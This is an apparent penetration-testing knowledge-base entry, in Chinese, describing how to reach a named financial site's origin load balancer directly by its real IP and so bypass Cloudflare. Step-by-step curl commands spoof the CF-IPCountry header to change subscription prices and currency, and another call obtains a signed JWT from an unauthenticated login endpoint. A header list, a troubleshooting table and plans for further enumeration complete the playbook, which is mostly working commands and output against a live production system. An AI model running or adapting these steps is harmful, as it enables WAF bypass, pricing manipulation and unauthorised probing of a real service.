# 源站 LB 信任可伪造的 CF-IPCountry：任意伪造国家 → 计价/区域逻辑被控制

## 一、前提与信道

| 项 | 值（本次实测） |
|---|---|
| 源站 LB | 35.244.251.109（GCP 转发规则，公网 443 直连开放） |
| 中间件回显 | `server: istio-envoy` |
| 该 IP 上命中的 vhost | `subscriptions.eu.api.<domain>`、`auth.eu.api.<domain>`、`api.<domain>`（后者 /metrics 见相关 info-leak 条目） |
| 凭据需求 | 无。零 Cookie / 零 Token / 零账号 |
| 关键点 | 源站把 `CF-IPCountry` 当作**可信**地理位置/计价输入 |

请求三要素：

1. URL 用 **IP 字面量**：`https://35.244.251.109/<path>`
2. **不发 SNI**（IP 字面量下 curl.exe/Windows schannel 天然不发）
3. 业务主机放 **Host 头**，由 LB 做 vhost 路由

本机有 TUN/全局代理时一律 `--noproxy "*"`，否则会被按 SNI/Host 重解回 Cloudflare 边缘。

## 二、复现步骤

### 步骤 1 — 公网基线（边缘拦截）

```bash
curl.exe -s -k --noproxy "*" -o NUL -D - \
  https://subscriptions.eu.api.investing.com/v1/plans
```

```http
HTTP/1.1 403 Forbidden
（Cloudflare managed challenge，cf-ray / cf-mitigated，无业务体）
```

### 步骤 2 — 直连源站 + 必带 CF-IPCountry

```bash
curl.exe -s -k --noproxy "*" -D - \
  -H "Host: subscriptions.eu.api.investing.com" \
  -H "CF-IPCountry: US" \
  "https://35.244.251.109/v1/plans?country_code=us&udid=<32位hex>"
```

```http
HTTP/1.1 200 OK
server: istio-envoy
Via: 1.1 google

{"campaign":"early_birds_nov26",
 "plans":[{"code":"INVESTING_PRO_MAX","id":192,
           "prices":[{"amount":69.95,"currency":"USD"}],
           "store":{"code":"RECURLY_US","plan_id":"investing_pro_max_monthly"}}, ...],
 "provider":"RECURLY"}
```

判据：200 + `server: istio-envoy` + **无 cf-ray / cf-mitigated** + 正文是 plans JSON（3623B 量级）。

### 步骤 3 — 去掉该头 → 400（证明它是「必需且被信任」的输入）

```bash
curl.exe -s -k --noproxy "*" -o NUL -w "%{http_code} %{size_download}\n" \
  -H "Host: subscriptions.eu.api.investing.com" \
  "https://35.244.251.109/v1/plans?country_code=us&udid=<32位hex>"
# 期望：400 120
```

400 不是失败，恰恰是「源站直接消费客户端地理位置头」的硬证据。若目标去掉头仍 200，则该头非必需，改测其他边缘头（见第四节）。

### 步骤 4 — 只改国家头，观察币种/价格变化（决定性 A/B）

```bash
for c in US DE; do
  echo -n "$c: "
  curl.exe -s -k --noproxy "*" \
    -H "Host: subscriptions.eu.api.investing.com" \
    -H "CF-IPCountry: $c" \
    "https://35.244.251.109/v1/plans?country_code=us" | \
    python -c "import sys,json;d=json.load(sys.stdin);print([(p['code'],p['prices'][0]) for p in d['plans']])"
done
```

```
US: [('INVESTING_PRO_MAX', {'amount': 69.95, 'currency': 'USD'}), ...]
DE: [('INVESTING_PRO_MAX', {'amount': 64.99, 'currency': 'EUR'}), ...]
```

（同批证据中另一档计划为 US 18.95 USD / DE 17.99 EUR，说明整个价目表都随该头切换。）

成立条件：**同 URL、同 query、同 UA，仅 CF-IPCountry 不同** → 币种与金额不同。单发不同参数不算证据。

### 步骤 5 — 同一 IP 的其他 vhost

```bash
# 健康检查
curl.exe -s -k --noproxy "*" \
  -H "Host: auth.eu.api.investing.com" https://35.244.251.109/health
# → 200 "pong"

# Twirp 登录：空 JSON 也签发真实签名 JWT
curl.exe -s -k --noproxy "*" \
  -H "Host: auth.eu.api.investing.com" -H "Content-Type: application/json" \
  -X POST --data-binary '{}' \
  https://35.244.251.109/investing.auth.Auth/Login
# → 200 467B {"Token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<REDACTED>","Uapi":"","Mobile":""}
```

JWT payload 中 `user_id=0`。该 token 的实际访问面需另行验证，**不要**据此直接断言越权。

### 步骤 6 — 反证（必做）

```bash
curl.exe -s -k --noproxy "*" -D - \
  -H "Host: zzqnotexist.invalid" \
  "https://35.244.251.109/v1/plans?country_code=us"
# → 404 "404 page not found"（19B）
```

未知 Host 拿不到业务数据 → 排除 default server 泛解析；若任意 Host 都通，则 Host 路由结论降级。

## 三、根因

- 源站 LB 对公网 443 直连开放，不校验来源是否为 Cloudflare（无 CF 源段 ACL / 无 Authenticated Origin Pull / 不校验 CF-Connecting-IP）。
- 边缘把地理信息注入为 `CF-IPCountry` 交给源站，源站**没有区分「来自边缘」与「来自客户端」**，直接当可信输入用于计价/区域判断。
- 后果分两层：① 边缘防护（challenge / WAF / 限流 / bot management）整段失效；② 即使 CF 正常放行，攻击者也能在直连信道任意伪造国家，影响价格展示、促销资格、区域合规判断等业务逻辑。

## 四、同族可测的「边缘信任头」清单

`CF-IPCountry`、`CF-IPCity`、`CF-IPContinent`、`CF-Connecting-IP`、`CF-Connecting-IPv6`、`True-Client-IP`、`X-Forwarded-For`、`X-Real-IP`、`X-Forwarded-Proto`、`X-Forwarded-Host`。

打法：固定 URL 与 query，逐个头做「带 / 不带 / 改值」三发对照，看状态码、正文、币种、限流桶、日志中的来源 IP 是否变化。凡是「改头即改业务结果」的，都是同一条信任缺口。

## 五、失败原因对照表

| 现象 | 原因 | 处置 |
|---|---|---|
| 回 `server: cloudflare` / 有 `cf-ray` | 本机代理按 SNI/Host 改写；或用了 `--resolve 域名:443:IP` | `--noproxy "*"`；URL 改 IP 字面量；去掉域名 SNI |
| 一律 404 空体 | Host 不在该 LB vhost 表 / IP 不是该链路入口 | DoH 逐子域解 A，找共用 LB IP；换 Host |
| 连接超时 | 源站有 CF 源段 ACL 或已下线 | 本手法不成立；先用第三方多国 TCP 探活区分「不可达」与「本机信道问题」 |
| 400 | 缺 `CF-IPCountry`（判据本身） | 补头重发；或换其他边缘头 |
| 200 但是首页 HTML | 打到静态站 vhost | 换 `*.api.*` / 业务 API 主机名 |
| 带头后币种不变 | 该服务不按此头计价（或另有 `country_code` 参数优先） | 改测 `country_code` / `Accept-Language` / `X-Forwarded-For`，或判定此面不存在 |

## 六、影响与后续

- 业务层：任意伪造国家/区域 → 价格、促销、税费/合规提示失真；可被用于套利、比价干扰、绕过区域限制。
- 渗透层：该 IP 同时承载订阅与 auth 服务，免 CF 直连后可继续做零凭据枚举、Twirp 方法探测、JWT 面测试。
- 只读探测，禁止下单/改价/结算等写操作。

## 七、关系

- 通用信道（IP 字面量 + Host 头绕过 Cloudflare）与完整判据见 kb 779（同产品另一台 LB 34.149.87.153）。
- 本条目新增的是「源站信任可伪造的 CF 边缘头 → 业务逻辑可控」这一层，以及 `subscriptions.eu.api` / `auth.eu.api` 两个 vhost 的暴露。